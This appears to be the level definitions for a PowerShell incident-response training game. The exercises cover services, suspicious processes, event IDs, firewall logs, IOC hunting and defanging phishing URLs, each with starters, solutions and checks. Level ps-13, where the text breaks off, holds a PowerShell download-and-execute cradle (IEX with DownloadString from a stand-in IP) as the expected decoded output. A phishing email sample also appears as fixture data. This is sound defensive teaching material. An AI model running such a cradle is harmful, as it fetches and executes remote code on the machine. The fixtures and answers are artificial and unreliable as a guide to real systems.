# PowerShell track

Levels for the PowerShell track of Breakpoint. Each level opens with "@@@ level <id>";
scripts/lib/breakpoint-levels.mjs documents the format. Files under /host/ps/ are the
fixtures behind mocked cmdlets such as Get-Service and Get-WinEvent; players never see them.

@@@ level ps-01
title: Console check
act: 1
concepts: variables, expandable strings, Write-Output
read: ps-basics

## brief

Windows incident response lives in PowerShell. Variables start with `$`, and a **double-quoted** string fills in any variables inside it (single quotes do not).

Using the variables in the starter, print:

```text
Host: WS-042
Logged-on user: ana
Open alerts: 3
```

## starter

```powershell starter
$computer = "WS-042"
$user = "ana"
$alerts = 3

Write-Output "Host: $computer"
```

## solution

```powershell solution
$computer = "WS-042"
$user = "ana"
$alerts = 3

Write-Output "Host: $computer"
Write-Output "Logged-on user: $user"
Write-Output "Open alerts: $alerts"
```

## hints

- One `Write-Output` per line.
- `"Open alerts: $alerts"` fills in the value; `'Open alerts: $alerts'` would print the dollar sign literally.
- A bare string on its own line is also written to the output: `"Logged-on user: $user"` works too.

## debrief

`Write-Output` sends **objects** down the pipeline, not just text; that is the big difference from Bash, and the rest of this track builds on it. `Write-Host` writes straight to the screen and cannot be piped or captured, so prefer `Write-Output` in scripts.

## check

- case main: Prints the status lines

@@@ level ps-02
title: Risky ports
act: 1
concepts: arrays, Where-Object, -in, .Count
read: ps-basics, ps-pipeline

## brief

A scan returned an array of open ports. For each port that is also in `$risky`, print `RISKY <port>`, in scan order. Then print a summary:

```text
RISKY 23
RISKY 3389
2 of 6 ports are risky
```

## starter

```powershell starter
$open = @(22, 23, 80, 443, 3389, 8080)
$risky = @(21, 23, 445, 3389, 5900)

# Keep the ports that are in $risky, report them, then print the summary.
```

## solution

```powershell solution
$open = @(22, 23, 80, 443, 3389, 8080)
$risky = @(21, 23, 445, 3389, 5900)

$found = @($open | Where-Object { $_ -in $risky })
foreach ($port in $found) {
    Write-Output "RISKY $port"
}
Write-Output "$($found.Count) of $($open.Count) ports are risky"
```

## hints

- `$open | Where-Object { $_ -in $risky }` keeps the ports that appear in `$risky`; `$_` is the current item.
- Wrap the result in `@( )` so it is always an array, even with one match.
- Inside a string, a property needs a subexpression: `"$($found.Count)"`, not `"$found.Count"`.

## debrief

`"$found.Count"` is a classic PowerShell bug: it expands `$found` and then prints the literal text `.Count`. Any expression inside a string needs `$( )`.

## check

- case main: The scan results

@@@ level ps-03
title: Stopped services
act: 1
concepts: Get-Service, Where-Object, Sort-Object, -and
read: ps-pipeline, windows-services

## brief

Malware likes to switch security tools off. `Get-Service` lists this machine's services. Find every service that is set to start **Automatically** but is currently **Stopped**, sorted by name:

```text
WinDefend (Microsoft Defender Antivirus Service) is Stopped
```

Each service has `Name`, `DisplayName`, `Status` and `StartType` properties. Run `Get-Service` on its own first to see them.

## files

```file /host/ps/Get-Service.json
[
  {"Name": "wuauserv", "DisplayName": "Windows Update", "Status": "Running", "StartType": "Manual"},
  {"Name": "WinDefend", "DisplayName": "Microsoft Defender Antivirus Service", "Status": "Stopped", "StartType": "Automatic"},
  {"Name": "Spooler", "DisplayName": "Print Spooler", "Status": "Running", "StartType": "Automatic"},
  {"Name": "EventLog", "DisplayName": "Windows Event Log", "Status": "Running", "StartType": "Automatic"},
  {"Name": "mpssvc", "DisplayName": "Windows Defender Firewall", "Status": "Stopped", "StartType": "Automatic"},
  {"Name": "RemoteRegistry", "DisplayName": "Remote Registry", "Status": "Stopped", "StartType": "Disabled"},
  {"Name": "Sense", "DisplayName": "Windows Defender Advanced Threat Protection Service", "Status": "Stopped", "StartType": "Manual"}
]
```

## starter

```powershell starter
Get-Service
```

## solution

```powershell solution
Get-Service |
    Where-Object { $_.StartType -eq "Automatic" -and $_.Status -eq "Stopped" } |
    Sort-Object Name |
    ForEach-Object { "$($_.Name) ($($_.DisplayName)) is $($_.Status)" }
```

## hints

- Combine two conditions with `-and`: `{ $_.StartType -eq "Automatic" -and $_.Status -eq "Stopped" }`.
- `Sort-Object Name` sorts by a property.
- `ForEach-Object { "..." }` turns each service into a line of text.

## debrief

A stopped Defender (`WinDefend`) or firewall (`mpssvc`) on a machine where they should run is worth an alert by itself. Note that `-eq` on strings ignores case in PowerShell; use `-ceq` when case matters.

## check

- case main: This machine's services

@@@ level ps-04
title: Odd processes
act: 1
concepts: Get-Process, -like, wildcards, -or
read: ps-pipeline, windows-processes

## brief

Legitimate programs run from `C:\Windows` and `C:\Program Files`. Malware often runs from folders any user can write to. List every process whose `Path` is inside one of these, sorted by `Id`:

- `C:\Users\Public\`
- any `\AppData\Local\Temp\` folder
- `C:\ProgramData\` (directly or in a subfolder)

```text
PID 4410 svch0st C:\Users\Public\svch0st.exe
```

Some processes have no `Path` at all (system processes): skip them.

## files

```file /host/ps/Get-Process.json
[
  {"Id": 4, "ProcessName": "System", "Path": null},
  {"Id": 812, "ProcessName": "svchost", "Path": "C:\\Windows\\System32\\svchost.exe"},
  {"Id": 3880, "ProcessName": "explorer", "Path": "C:\\Windows\\explorer.exe"},
  {"Id": 4410, "ProcessName": "svch0st", "Path": "C:\\Users\\Public\\svch0st.exe"},
  {"Id": 4188, "ProcessName": "firefox", "Path": "C:\\Program Files\\Mozilla Firefox\\firefox.exe"},
  {"Id": 2960, "ProcessName": "invoice_viewer", "Path": "C:\\Users\\ana\\AppData\\Local\\Temp\\7zS1A2B\\invoice_viewer.exe"},
  {"Id": 5120, "ProcessName": "wupd", "Path": "C:\\ProgramData\\wupd\\wupd.exe"},
  {"Id": 3016, "ProcessName": "Teams", "Path": "C:\\Users\\ana\\AppData\\Local\\Microsoft\\Teams\\current\\Teams.exe"}
]
```

## starter

```powershell starter
Get-Process | Sort-Object Id | ForEach-Object { "PID $($_.Id) $($_.ProcessName) $($_.Path)" }
```

## solution

```powershell solution
Get-Process |
    Where-Object {
        $_.Path -like "C:\Users\Public\*" -or
        $_.Path -like "*\AppData\Local\Temp\*" -or
        $_.Path -like "C:\ProgramData\*"
    } |
    Sort-Object Id |
    ForEach-Object { "PID $($_.Id) $($_.ProcessName) $($_.Path)" }
```

## hints

- `-like` uses wildcards: `*` matches anything. `$_.Path -like "C:\Users\Public\*"` is true for files in that folder.
- Join the three tests with `-or` inside one `Where-Object`.
- A missing `Path` is `$null`, and `$null -like "C:\*"` is false, so system processes drop out on their own.
- Teams lives under `AppData\Local` but not `Temp`: make sure your pattern includes `Temp`.

## debrief

`svch0st` (with a zero) in `C:\Users\Public` is a textbook masquerade: a familiar name in the wrong place. Path-based rules like these are crude but effective; EDR products layer signer and parent-process checks on top.

## check

- case main: This machine's processes

@@@ level ps-05
title: Event tally
act: 1
concepts: hashtables, ++, GetEnumerator(), Sort-Object
read: ps-collections

## brief

`events.txt` holds one Windows event ID per line. Count each ID with a **hashtable** and print the totals, most frequent first, with a short name from `$names`:

```text
4625 failed logon: 5
4624 logon: 3
4672 admin logon: 1
```

IDs not in `$names` are shown as `unknown`. Blank lines are skipped.

## files

```file events.txt
4624
4625
4625
4672
4625

4624
4625
4625
4624
```

```file events.txt case=other
4720
4732
4720
1102
4720
```

## starter

```powershell starter
$names = @{ "4624" = "logon"; "4625" = "failed logon"; "4672" = "admin logon"; "4720" = "account created"; "4732" = "added to group" }
$counts = @{}

foreach ($line in Get-Content events.txt) {
    $id = $line.Trim()
    # Skip blanks, then add one to $counts[$id].
}

# Print the counts, most frequent first.
```

## solution

```powershell solution
$names = @{ "4624" = "logon"; "4625" = "failed logon"; "4672" = "admin logon"; "4720" = "account created"; "4732" = "added to group" }
$counts = @{}

foreach ($line in Get-Content events.txt) {
    $id = $line.Trim()
    if (-not $id) { continue }
    $counts[$id]++
}

$counts.GetEnumerator() |
    Sort-Object @{ Expression = "Value"; Descending = $true }, Name |
    ForEach-Object {
        $name = if ($names.ContainsKey($_.Name)) { $names[$_.Name] } else { "unknown" }
        "$($_.Name) ${name}: $($_.Value)"
    }
```

## hints

- `$counts[$id]++` works even the first time: a missing key starts as `$null`, which `++` treats as 0.
- A hashtable has no order. `$counts.GetEnumerator()` gives `Name`/`Value` pairs you can sort.
- `Sort-Object @{ Expression = "Value"; Descending = $true }, Name` sorts by count, highest first, then by ID.
- Write `${name}:` in a string: `$name:` would be read as a drive-qualified variable.

## debrief

Event 1102 (the audit log was cleared) in the hidden case should always page someone: attackers clear logs to hide what came before. Knowing a handful of IDs (4624, 4625, 4672, 4720, 4732, 1102, 7045) covers most first-look triage.

## check

- case main: A morning's events
- case other: Account changes

@@@ level ps-06
title: Password rules
act: 1
concepts: functions, param(), -cmatch, return values
read: ps-functions, ps-strings

## brief

Write `Test-PasswordPolicy`. It takes `-Password` and `-Banned` and returns the list of rules the password breaks, in this order:

1. `too short` (fewer than 12 characters)
2. `no uppercase`, `no lowercase`, `no digit`
3. `no symbol` (no character outside A-Z, a-z and 0-9)
4. `banned` (the password, lower-cased, is in `$Banned`)

Careful: PowerShell's `-match` **ignores case**, so `"abc" -match "[A-Z]"` is `$true`. Use `-cmatch` for case-sensitive tests.

## starter

```powershell starter
function Test-PasswordPolicy {
    param([string]$Password, [string[]]$Banned)
    $problems = @()
    if ($Password.Length -lt 12) { $problems += "too short" }
    if ($Password -notmatch "[A-Z]") { $problems += "no uppercase" }
    return $problems
}
```

## solution

```powershell solution
function Test-PasswordPolicy {
    param([string]$Password, [string[]]$Banned)
    $problems = @()
    if ($Password.Length -lt 12) { $problems += "too short" }
    if ($Password -cnotmatch "[A-Z]") { $problems += "no uppercase" }
    if ($Password -cnotmatch "[a-z]") { $problems += "no lowercase" }
    if ($Password -notmatch "[0-9]") { $problems += "no digit" }
    if ($Password -notmatch "[^A-Za-z0-9]") { $problems += "no symbol" }
    if ($Banned -contains $Password.ToLower()) { $problems += "banned" }
    return $problems
}
```

```powershell tail
$banned = @("password123!", "winter2025!", "letmein")
foreach ($pw in @("Tr0ub4dor&3xyz", "short1!", "alllowercase123!", "ALLUPPER123!", "NoDigitsHere!!", "NoSymbols12345", "Password123!", "Winter2025!")) {
    $result = @(Test-PasswordPolicy -Password $pw -Banned $banned)
    if ($result.Count) { "$pw -> $($result -join ', ')" } else { "$pw -> ok" }
}
```

## hints

- `-cnotmatch "[A-Z]"` is true when there is no upper-case letter at all.
- `[^A-Za-z0-9]` matches any character that is not a letter or digit.
- `$Banned -contains $Password.ToLower()` checks the list.

## debrief

Case-insensitive defaults (`-eq`, `-match`, `-like`, `-contains`) are friendly for admins and a trap in security code: a check meant to block `Admin` also blocks `admin`, and one meant to require an upper-case letter passes without one. Reach for the `c` versions whenever case is part of the rule.

## check

- case main: Checks every password
- require /cnotmatch|cmatch/: Use a case-sensitive operator (-cmatch or -cnotmatch) for the letter checks.

@@@ level ps-07
title: Firewall drops
act: 2
concepts: Get-Content, -split, Group-Object, calculated sort
read: ps-strings, ps-collections, windows-firewall

## brief

The Windows Firewall log, `pfirewall.log`, is space-separated with a `#Fields:` header. Count the **DROP** lines per destination port and protocol and print them, most drops first (ties by port number):

```text
445/TCP 4
3389/TCP 2
```

Skip the `#` header lines. The columns are listed in the `#Fields:` line: `dst-port` is the 8th field.

## files

```file pfirewall.log
#Version: 1.5
#Software: Microsoft Windows Firewall
#Time Format: Local
#Fields: date time action protocol src-ip dst-ip src-port dst-port size tcpflags tcpsyn tcpack tcpwin icmptype icmpcode info path
2025-03-14 02:10:01 DROP TCP 203.0.113.9 10.0.4.15 51544 445 52 S 3871 0 64240 - - - RECEIVE
2025-03-14 02:10:02 DROP TCP 203.0.113.9 10.0.4.15 51545 3389 52 S 3872 0 64240 - - - RECEIVE
2025-03-14 02:10:04 ALLOW TCP 10.0.4.15 10.0.9.3 50110 443 0 - - - - - - - SEND
2025-03-14 02:10:05 DROP TCP 198.51.100.23 10.0.4.15 40022 445 52 S 3873 0 64240 - - - RECEIVE
2025-03-14 02:10:07 DROP UDP 198.51.100.23 10.0.4.15 40023 137 78 - - - - - - - RECEIVE
2025-03-14 02:10:09 DROP TCP 198.51.100.23 10.0.4.15 40024 445 52 S 3874 0 64240 - - - RECEIVE
2025-03-14 02:10:11 DROP TCP 203.0.113.9 10.0.4.15 51546 3389 52 S 3875 0 64240 - - - RECEIVE
2025-03-14 02:10:15 DROP TCP 203.0.113.9 10.0.4.15 51547 445 52 S 3876 0 64240 - - - RECEIVE
```

```file pfirewall.log case=ties
#Fields: date time action protocol src-ip dst-ip src-port dst-port size tcpflags tcpsyn tcpack tcpwin icmptype icmpcode info path
2025-03-15 03:00:01 DROP TCP 192.0.2.7 10.0.4.15 1 5985 52 S 1 0 64240 - - - RECEIVE
2025-03-15 03:00:02 DROP TCP 192.0.2.7 10.0.4.15 2 22 52 S 1 0 64240 - - - RECEIVE
2025-03-15 03:00:03 DROP TCP 192.0.2.7 10.0.4.15 3 5985 52 S 1 0 64240 - - - RECEIVE
2025-03-15 03:00:04 DROP TCP 192.0.2.7 10.0.4.15 4 22 52 S 1 0 64240 - - - RECEIVE
2025-03-15 03:00:05 DROP TCP 192.0.2.7 10.0.4.15 5 135 52 S 1 0 64240 - - - RECEIVE
2025-03-15 03:00:06 DROP UDP 192.0.2.7 10.0.4.15 6 135 52 - - - - - - - RECEIVE
```

## starter

```powershell starter
$drops = foreach ($line in Get-Content pfirewall.log) {
    if ($line.StartsWith("#")) { continue }
    $fields = $line -split " "
    # Output "<port>/<protocol>" for DROP lines.
}

# Group them, then print the counts.
```

## solution

```powershell solution
$drops = foreach ($line in Get-Content pfirewall.log) {
    if ($line.StartsWith("#")) { continue }
    $fields = $line -split " "
    if ($fields[2] -eq "DROP") {
        [pscustomobject]@{ Key = "$($fields[7])/$($fields[3])"; Port = [int]$fields[7] }
    }
}

$drops |
    Group-Object Key |
    Sort-Object @{ Expression = "Count"; Descending = $true }, @{ Expression = { $_.Group[0].Port } }, Name |
    ForEach-Object { "$($_.Name) $($_.Count)" }
```

## hints

- Arrays count from 0, so the 8th field is `$fields[7]`, the action is `$fields[2]` and the protocol `$fields[3]`.
- `Group-Object` collects equal values; each group has a `Name` and a `Count`.
- Sorting by the group name as text puts `22` after `135`. Keep the port as an `[int]` (a small `[pscustomobject]` per drop works well) and sort ties by it.

## debrief

Inbound drops on 445 (SMB) and 3389 (RDP) from the internet are background noise for any exposed host, but the same drops from an **internal** address mean something inside is scanning. Port 5985 is WinRM, a favourite for lateral movement.

## check

- case main: The sample log
- case ties: Equal counts

@@@ level ps-08
title: Stale admins
act: 2
concepts: Import-Csv, [datetime], date arithmetic, -join
read: ps-csv, ps-dates

## brief

An access review in PowerShell: `users.csv` lists every account. For each **admin**, flag:

- `stale (N days)`: last logon more than 90 days ago (`Get-Date` is fixed at 14 March 2025, 09:30)
- `no MFA`: the `MfaEnabled` column is `False`

Print one line per admin with a problem, in file order:

```text
mbrooks: stale (174 days)
svc_backup: stale (365 days), no MFA
```

If every admin is fine, print `All admin accounts look healthy`.

## files

```file users.csv
SamAccountName,Role,LastLogon,MfaEnabled
ana,analyst,2025-03-13,True
mbrooks,admin,2024-09-21,True
jlee,admin,2025-03-01,True
svc_backup,admin,2024-03-14,False
raj,analyst,2024-01-02,False
okafor,admin,2025-02-10,True
```

```file users.csv case=edge
SamAccountName,Role,LastLogon,MfaEnabled
exactly90,admin,2024-12-14,True
day91,admin,2024-12-13,True
nomfa,Admin,2025-03-14,False
```

```file users.csv case=healthy
SamAccountName,Role,LastLogon,MfaEnabled
jlee,admin,2025-03-01,True
```

## starter

```powershell starter
$today = Get-Date

foreach ($row in Import-Csv users.csv) {
    # $row.SamAccountName, $row.Role, $row.LastLogon, $row.MfaEnabled are all strings.
}
```

## solution

```powershell solution
$today = Get-Date
$found = $false

foreach ($row in Import-Csv users.csv) {
    if ($row.Role -ne "admin") { continue }
    $problems = @()
    $age = ($today - [datetime]$row.LastLogon).Days
    if ($age -gt 90) { $problems += "stale ($age days)" }
    if ($row.MfaEnabled -eq "False") { $problems += "no MFA" }
    if ($problems.Count) {
        $found = $true
        "$($row.SamAccountName): $($problems -join ', ')"
    }
}

if (-not $found) { "All admin accounts look healthy" }
```

## hints

- `Import-Csv` turns each row into an object whose properties are the column names; every value is a string.
- `[datetime]"2024-09-21"` converts the text; subtracting two dates gives a `TimeSpan`, and `.Days` is the whole days.
- `"False"` is a non-empty string, so `if ($row.MfaEnabled)` is always true. Compare with `-eq "False"` instead.
- `-ne "admin"` ignores case, so `Admin` counts as an admin.

## debrief

The `"False"` trap (any non-empty string is truthy) catches out experienced PowerShell users: CSV, registry and many APIs hand back text, not booleans. Convert or compare explicitly.

## check

- case main: The sample export
- case edge: Exactly 90 days and mixed case
- case healthy: Nothing to flag

@@@ level ps-09
title: Failed logons
act: 2
concepts: Get-WinEvent, -FilterHashtable, regex, Group-Object
read: ps-events, windows-events

## brief

Count failed logons (**event 4625** in the **Security** log) per target account, most first (ties by name):

```text
Administrator: 3 failed logons
deploy: 2 failed logons
```

Use `Get-WinEvent -FilterHashtable @{ LogName = "Security"; Id = 4625 }`: filtering at the source is much faster than piping every event to `Where-Object`.

Each event's `Message` has **two** `Account Name:` lines: the first is the *Subject* (the process reporting it, usually `-`), the second is the account that failed. Run the starter to see one.

## files

```file /host/ps/Get-WinEvent.json
[
  {"TimeCreated": "2025-03-14T02:20:00Z", "Id": 4624, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account was successfully logged on.\n\nSubject:\n\tAccount Name:\t\tWS-042$\n\nLogon Type:\t\t\t3\n\nNew Logon:\n\tAccount Name:\t\tana\n\nNetwork Information:\n\tSource Network Address:\t10.0.4.20"},
  {"TimeCreated": "2025-03-14T02:16:51Z", "Id": 4625, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account failed to log on.\n\nSubject:\n\tAccount Name:\t\t-\n\nLogon Type:\t\t\t3\n\nAccount For Which Logon Failed:\n\tAccount Name:\t\tdeploy\n\nNetwork Information:\n\tSource Network Address:\t192.0.2.44"},
  {"TimeCreated": "2025-03-14T02:16:44Z", "Id": 4625, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account failed to log on.\n\nSubject:\n\tAccount Name:\t\t-\n\nLogon Type:\t\t\t3\n\nAccount For Which Logon Failed:\n\tAccount Name:\t\tdeploy\n\nNetwork Information:\n\tSource Network Address:\t192.0.2.44"},
  {"TimeCreated": "2025-03-14T02:15:00Z", "Id": 7036, "LogName": "System", "ProviderName": "Service Control Manager", "Level": 4, "LevelDisplayName": "Information", "Message": "The Windows Update service entered the running state."},
  {"TimeCreated": "2025-03-14T02:13:12Z", "Id": 4625, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account failed to log on.\n\nSubject:\n\tAccount Name:\t\t-\n\nLogon Type:\t\t\t3\n\nAccount For Which Logon Failed:\n\tAccount Name:\t\tAdministrator\n\nNetwork Information:\n\tSource Network Address:\t203.0.113.9"},
  {"TimeCreated": "2025-03-14T02:13:09Z", "Id": 4625, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account failed to log on.\n\nSubject:\n\tAccount Name:\t\t-\n\nLogon Type:\t\t\t3\n\nAccount For Which Logon Failed:\n\tAccount Name:\t\tAdministrator\n\nNetwork Information:\n\tSource Network Address:\t203.0.113.9"},
  {"TimeCreated": "2025-03-14T02:13:05Z", "Id": 4625, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account failed to log on.\n\nSubject:\n\tAccount Name:\t\t-\n\nLogon Type:\t\t\t3\n\nAccount For Which Logon Failed:\n\tAccount Name:\t\tAdministrator\n\nNetwork Information:\n\tSource Network Address:\t203.0.113.9"},
  {"TimeCreated": "2025-03-14T02:12:00Z", "Id": 4625, "LogName": "Microsoft-Windows-Test/Operational", "ProviderName": "Test", "Level": 4, "LevelDisplayName": "Information", "Message": "Not a security event.\n\tAccount Name:\t\tdecoy\n\tAccount Name:\t\tdecoy"}
]
```

```file /host/ps/Get-WinEvent.json case=quiet
[
  {"TimeCreated": "2025-03-15T08:00:00Z", "Id": 4624, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account was successfully logged on.\n\nSubject:\n\tAccount Name:\t\tWS-042$\n\nNew Logon:\n\tAccount Name:\t\tana"}
]
```

## starter

```powershell starter
$events = Get-WinEvent -FilterHashtable @{ LogName = "Security"; Id = 4625 }
$events[0].Message
```

## solution

```powershell solution
$events = Get-WinEvent -FilterHashtable @{ LogName = "Security"; Id = 4625 } -ErrorAction SilentlyContinue

$accounts = foreach ($e in $events) {
    $names = [regex]::Matches($e.Message, "Account Name:\s+(\S+)")
    $names[1].Groups[1].Value
}

if (-not $accounts) {
    "No failed logons"
} else {
    $accounts |
        Group-Object |
        Sort-Object @{ Expression = "Count"; Descending = $true }, Name |
        ForEach-Object { "$($_.Name): $($_.Count) failed logons" }
}
```

## hints

- `[regex]::Matches($text, "Account Name:\s+(\S+)")` returns every match; `[1]` is the second one, and `.Groups[1].Value` its captured name.
- When nothing matches, `Get-WinEvent` writes an error. `-ErrorAction SilentlyContinue` keeps the output clean; then print `No failed logons`.
- `Group-Object` with no property groups the strings themselves.

## debrief

Parsing `Message` works everywhere but is fragile: the text is localised, so a German server writes `Kontoname`. The robust way is `$e.Properties[5].Value` (TargetUserName for 4625) or the event's XML, which never changes language.

## check

- case main: A night of failures
- case quiet: No failures at all
- require /FilterHashtable/: Filter at the source with -FilterHashtable.

@@@ level ps-10
title: Defang
act: 2
concepts: [regex]::Matches, [uri], -replace, Select-Object -Unique
read: ps-regex, ps-strings

## brief

A phishing email has been reported. Pull every URL out of `report.eml`, without repeats and in the order they first appear, and **defang** each one so nobody can click it by accident:

- the leading `http` becomes `hxxp`
- every `.` in the **host name** becomes `[.]` (the path is left alone)

```text
hxxps://login-kestrel[.]example/verify?user=ana
```

A URL ends at whitespace, a quote or `<`/`>`. Trailing `.`, `,` or `)` belong to the sentence, not the URL: trim them. Finish with `N unique URLs`.

## files

```file report.eml
From: "IT Service Desk" <it-support@kestrel-helpdesk.example>
Subject: Action required: password expiry

Your password expires today. Sign in at https://login-kestrel.example/verify?user=ana to keep it.
If that fails, use http://203.0.113.50/reset.php.
(Backup link: https://login-kestrel.example/verify?user=ana)
<a href="https://cdn.files-share.example/doc/invoice.html">View invoice</a>
```

```file report.eml case=more
Click https://a.b.example/one, then https://a.b.example/two.
HTTPS://SHOUTY.EXAMPLE/X is the same as nothing else.
```

## starter

```powershell starter
$text = Get-Content report.eml -Raw
$found = [regex]::Matches($text, "https?://[^\s""'<>]+") | ForEach-Object { $_.Value }
$found
```

## solution

```powershell solution
$text = Get-Content report.eml -Raw
$found = [regex]::Matches($text, "https?://[^\s""'<>]+") | ForEach-Object { $_.Value.TrimEnd(".", ",", ")") }
$unique = @($found | Select-Object -Unique)

foreach ($url in $unique) {
    $hostName = ([uri]$url).Host
    $defanged = $url -replace "^http", "hxxp"
    $index = $defanged.ToLower().IndexOf($hostName)
    $defanged.Substring(0, $index) + $defanged.Substring($index, $hostName.Length).Replace(".", "[.]") + $defanged.Substring($index + $hostName.Length)
}
"$($unique.Count) unique URLs"
```

## hints

- `.TrimEnd(".", ",", ")")` removes those characters from the end only.
- `Select-Object -Unique` drops repeats and keeps first-seen order.
- `([uri]$url).Host` gives the host name, lower-cased; find where it starts with `$url.ToLower().IndexOf($hostName)`, then rebuild the URL from three `Substring` pieces.
- `-replace "^http", "hxxp"` is case-insensitive, so `HTTPS://` becomes `hxxpS://`.

## debrief

Defanging (`hxxp`, `[.]`) is standard practice in tickets, chat and reports: mail clients and chat apps auto-link anything that looks like a URL, and one stray click on a live phishing link can undo an investigation.

## check

- case main: The reported email
- case more: Punctuation and capitals

@@@ level ps-11
title: Alert queue
act: 2
concepts: ConvertFrom-Json, Where-Object, Group-Object, ordered output
read: ps-json

## brief

`alerts.json` is an export of endpoint alerts. Ignore alerts whose `status` is `Resolved`. Then print:

1. a count for each severity, always in the order `High`, `Medium`, `Low`, including zeros
2. every open **High** alert as `DEVICE: title`, oldest first (by `createdDateTime`)

```text
High: 2
Medium: 1
Low: 0
WS-042: Suspicious PowerShell command line
WS-017: Credential dumping tool detected
```

## files

```file alerts.json
[
  {"id": "da01", "title": "Suspicious PowerShell command line", "severity": "High", "deviceName": "WS-042", "status": "New", "createdDateTime": "2025-03-14T02:41:40Z"},
  {"id": "da02", "title": "Unusual sign-in location", "severity": "Medium", "deviceName": "WS-042", "status": "InProgress", "createdDateTime": "2025-03-14T02:42:10Z"},
  {"id": "da03", "title": "Ransomware behaviour blocked", "severity": "High", "deviceName": "WS-011", "status": "Resolved", "createdDateTime": "2025-03-13T18:00:00Z"},
  {"id": "da04", "title": "Credential dumping tool detected", "severity": "High", "deviceName": "WS-017", "status": "New", "createdDateTime": "2025-03-14T03:05:00Z"},
  {"id": "da05", "title": "Potentially unwanted application", "severity": "Low", "deviceName": "WS-030", "status": "Resolved", "createdDateTime": "2025-03-12T09:00:00Z"},
  {"id": "da06", "title": "Informational: new admin tool", "severity": "Informational", "deviceName": "WS-030", "status": "New", "createdDateTime": "2025-03-14T04:00:00Z"}
]
```

```file alerts.json case=calm
[
  {"id": "db01", "title": "Potentially unwanted application", "severity": "Low", "deviceName": "WS-030", "status": "New", "createdDateTime": "2025-03-15T09:00:00Z"},
  {"id": "db02", "title": "Old malware", "severity": "High", "deviceName": "WS-001", "status": "Resolved", "createdDateTime": "2025-03-01T09:00:00Z"}
]
```

## starter

```powershell starter
$alerts = Get-Content alerts.json -Raw | ConvertFrom-Json
$alerts | Select-Object title, severity, status
```

## solution

```powershell solution
$alerts = Get-Content alerts.json -Raw | ConvertFrom-Json
$open = @($alerts | Where-Object { $_.status -ne "Resolved" })

foreach ($level in "High", "Medium", "Low") {
    $count = @($open | Where-Object { $_.severity -eq $level }).Count
    "${level}: $count"
}

$open |
    Where-Object { $_.severity -eq "High" } |
    Sort-Object createdDateTime |
    ForEach-Object { "$($_.deviceName): $($_.title)" }
```

## hints

- `Get-Content -Raw` reads the whole file as one string, which is what `ConvertFrom-Json` wants.
- Loop over the fixed list `"High", "Medium", "Low"` so the order never changes and zeros still print.
- `@( ... ).Count` counts safely even when nothing matches.

## debrief

Sorting a queue by severity, then age, is the heart of SOC triage. The resolved ransomware alert is a reminder that "resolved" deserves a second look on the same device: attackers often come back.

## check

- case main: The alert export
- case calm: A quiet queue

@@@ level ps-12
title: IOC hunt
act: 2
concepts: Select-String, -SimpleMatch, MatchInfo, -f
read: ps-select-string

## brief

Threat intelligence sent indicators (`iocs.txt`: domains and IPs, one per line). Search every `.log` file in `logs\` for them and print each hit, in file then line order:

```text
dns.log:2: evil-cdn.example
```

Then print `N hits in M files`.

Indicators contain dots, and in a regular expression `.` matches **any** character: `evil-cdn.example` would also match `evil-cdnXexample`. Use `-SimpleMatch` so the indicators are matched literally.

## files

```file iocs.txt
evil-cdn.example
203.0.113.50
update-check.example
```

```file logs/dns.log
2025-03-14T02:40:01Z query A intranet.kestrel.example from 10.0.4.20
2025-03-14T02:41:44Z query A evil-cdn.example from 10.0.4.42
2025-03-14T02:41:45Z query A evil-cdnXexample.net from 10.0.4.42
```

```file logs/proxy.log
2025-03-14T02:41:46Z 10.0.4.42 GET http://203.0.113.50/stage2.ps1 200
2025-03-14T02:42:00Z 10.0.4.42 GET https://update-check.example/v2 200
2025-03-14T02:43:00Z 10.0.4.20 GET https://www.kestrel.example/ 200
```

```file logs/readme.txt
evil-cdn.example appears here but this is not a log file.
```

```file logs/auth.log case=more
2025-03-15T01:00:00Z failed login from 203.0.113.50
2025-03-15T01:00:00Z failed login from 203.0.113.5
2025-03-15T01:00:01Z failed login from 203.0.113.500
```

## starter

```powershell starter
$iocs = Get-Content iocs.txt
Select-String -Path logs\*.log -Pattern $iocs
```

## solution

```powershell solution
$iocs = Get-Content iocs.txt
$hits = @(Select-String -Path logs\*.log -Pattern $iocs -SimpleMatch)

foreach ($hit in $hits) {
    "{0}:{1}: {2}" -f $hit.Filename, $hit.LineNumber, $hit.Pattern
}
$files = @($hits | Select-Object -ExpandProperty Filename -Unique)
"$($hits.Count) hits in $($files.Count) files"
```

## hints

- `-Pattern` accepts an array, so one `Select-String` checks every indicator.
- Each result is a `MatchInfo` with `Filename`, `LineNumber`, `Line` and `Pattern` (the indicator that matched).
- `"{0}:{1}: {2}" -f a, b, c` fills in the numbered slots.
- `Select-Object -ExpandProperty Filename -Unique` gives the distinct file names.

## debrief

Look at the hidden case: `203.0.113.500` contains `203.0.113.50` as text. Substring matching on IPs over-reports, so mature tools match whole tokens (`\b203\.0\.113\.50\b`) or parse the field first. Literal matching fixes one class of false positive; boundaries fix the next.

## check

- case main: The day's logs
- case more: Another log
- require /SimpleMatch/: Match the indicators literally with -SimpleMatch.

@@@ level ps-13
title: Encoded commands
act: 3
concepts: Get-CimInstance, -match, $Matches, [Convert], [Text.Encoding]
read: ps-encoding, windows-processes

## brief

`Get-CimInstance Win32_Process` shows every process with its full `CommandLine`. Find PowerShell processes started with an encoded command (`-e`, `-enc` or `-EncodedCommand`, any case, followed by Base64) and decode them, in process ID order:

```text
PID 4120: IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.50/stage2.ps1')
```

PowerShell encodes the script as UTF-16LE before Base64, which .NET calls `[Text.Encoding]::Unicode`.

## files

```file /host/ps/Get-CimInstance.json
[
